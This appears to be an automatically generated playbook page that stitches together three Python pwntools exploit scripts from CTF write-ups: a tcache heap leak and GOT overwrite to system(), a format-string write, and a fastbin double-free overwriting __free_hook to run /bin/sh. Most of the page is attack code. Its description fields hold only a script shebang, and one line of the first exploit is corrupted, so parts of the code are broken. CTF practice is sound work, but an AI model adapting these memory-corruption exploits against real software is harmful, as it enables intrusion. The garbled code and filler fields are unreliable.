# working.exploit

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-77E050E42D30CF12`
> Repository: nobodyisnobody/write-ups
> Original path: DiceCTF@HOPE.2022/pwn/catastrophe/working.exploit.py
> Source: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/DiceCTF@HOPE.2022/pwn/catastrophe/working.exploit.py
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `heap_exploitation`
**Platform:** DiceCTF@HOPE.2022
**Difficulty:** 

## Description

!/usr/bin/env python -*- coding: utf-8 -*-

## Concept

!/usr/bin/env python -*- coding: utf-8 -*-

## Objective

Use the documented working.exploit script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- working.exploit
- binary_exploitation
- Python

## Tools

python, pwntools, netcat

## Phases

### analysis: Review the documented script

!/usr/bin/env python -*- coding: utf-8 -*-

**Expected:** The script's inputs and assumptions match the target.

### exploitation: working.exploit

Run the documented working.exploit script with challenge-specific values.

```python
#!/usr/bin/env python
# -*- coding: utf-8 -*-
from pwn import *

context.update(arch="amd64", os="linux")
context.log_level = 'info'

exe = ELF("./catastrophe")
libc = ELF("/lib/x86_64-linux-gnu/libc.so.6")
ld = ELF("./ld-linux-x86-64.so.2")

host, port = "mc.ax", "31273"

if args.REMOTE:
  p = remote(host,port)
else:
  p = process([exe.path])

def alloc(idx,size,data):
  p.sendlineafter('> ', '1')
  p.sendlineafter('Index?\n', str(idx))
  p.sendlineafter('Size?\n', str(size))
  p.sendlineafter('content: ', data)

def free(idx):
  p.sendlineafter('> ', '2')
  p.sendlineafter('Index?\n', str(idx))

def view(idx):
  p.sendlineafter('> ', '3')
  p.sendlineafter('Index?\n', str(idx))

# alloc 9 tcache chunks
for i in range(9):
  alloc(i,0x200,'A')

# free 8 tcache chunks, (last one goes to unsorted)
for i in range(8):
  free(i)

# leak heap address
view(0)
p.recvuntil(b'\x3e\x20',drop=True)
heap = u64(p.recvuntil('\n', drop=True).ljust(8,'\x00')) >12)) + p64(heap+0x10))
alloc(1,0x28, 'cat flag*;echo PIPO\x00')
alloc(2,0x28, 'cat flag*;echo PIPO\x00')
#
alloc(3,0x28,p64(libc.address+0x19f1c0)+ p64(libc.sym['system']))

# now puts , will call system , because we modify got entry callex by puts (strlen), so execute command in chunk 2
p.sendline('3')
p.clean()
p.sendline('2')
print(p.recvuntil('PIPO',drop=True))
p.clean()

p.interactive()
```

**Expected:** The script produces the documented output or exploit result.

### exploitation: working.exploit

Run the documented working.exploit script with challenge-specific values.

```python
#!/usr/bin/env python
# -*- coding: utf-8 -*-
from pwn import *

context.update(arch="amd64", os="linux")
context.log_level = 'info'

exe = ELF('./luckydice')

host, port = "mc.ax", "31849"

if args.REMOTE:
  p = remote(host,port)
else:
  p = process(exe.path)

p.sendlineafter('roll? ', '1')
p.sendlineafter('charm: ', '%243c%10$hhn')

p.interactive()
```

**Expected:** The script produces the documented output or exploit result.

### exploitation: working.exploit

Run the documented working.exploit script with challenge-specific values.

```python
#!/usr/bin/env python
# -*- coding: utf-8 -*-
from pwn import *

context.update(arch="amd64", os="linux")
context.log_level = 'info'

exe = ELF("./notes_patched")
libc = ELF("./libc-2.31.so")
ld = ELF("./ld-2.31.so")

rop = ROP(exe)

host, port = "notes.nc.jctf.pro", "5001"

if args.REMOTE:
  p = remote(host,port)
else:
  p = process([exe.path])

def add(size,data):
  p.sendlineafter('> ', '1')
  p.sendlineafter('size: ', str(size))
  p.sendafter('content: ', data)

def free(idx):
  p.sendlineafter('> ', '2')
  p.sendlineafter('id: ', str(idx))

def view(idx):
  p.sendlineafter('> ', '3')
  p.sendlineafter('id: ', str(idx))

p.sendlineafter('(0-10): ', '-10')

# alloc 9 chunks 0x100 size in tcache
for i in range(9):
  add(0xf8,chr(0x41+i))

# free 8 of them, to make last goes in unsorted
for i in range(8):
  free(i)

# leak unsorted main_arena address
view(7)
leak = u64(p.recvuntil('\n',drop=True).ljust(8,'\x00'))
print('leak = '+hex(leak))
# calculate libc base
libc.address = leak - 0x1ecbe0
print('libc base = '+hex(libc.address))

# string of command to be executed at the end
add(0xf8,'/bin/sh\x00')

# now we do a fastbin dup attack
# alloc 10 x 0x20 size tcache 
for i in range(10):
  add(0x18,chr(0x41+i))

# free 7 of them to fill tcache line of size 0x20
for i in range(7):
  free(i+10)

# double free one chunk in fastbin
free(17)
free(18)
free(17)

# now empty the 0x20 tcache line
for i in range(7):
  add(0x18,'A')

# do the fastbin dup attack, to get an allocation on __free_hook
add(0x18,p64(libc.sym['__free_hook']))
add(0x18,'B')
add(0x18,'C')
# overwrite __free_hook with system() address
add(0x18,p64(libc.sym['system']))

# execute out command
free(9)

p.sendline('cat /pwn/flag.txt')
p.interactive()
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `nobodyisnobody/write-ups`
- Path: `DiceCTF@HOPE.2022/pwn/catastrophe/working.exploit.py`
- Commit: `b9cec85168dd73a9e9329b44420024c64f48b8c1`
- URL: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/DiceCTF@HOPE.2022/pwn/catastrophe/working.exploit.py
- Source: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/DiceCTF@HOPE.2022/pwn/dice/working.exploit.py
- Source: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/justCTF.2022/pwn/notes/working.exploit.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
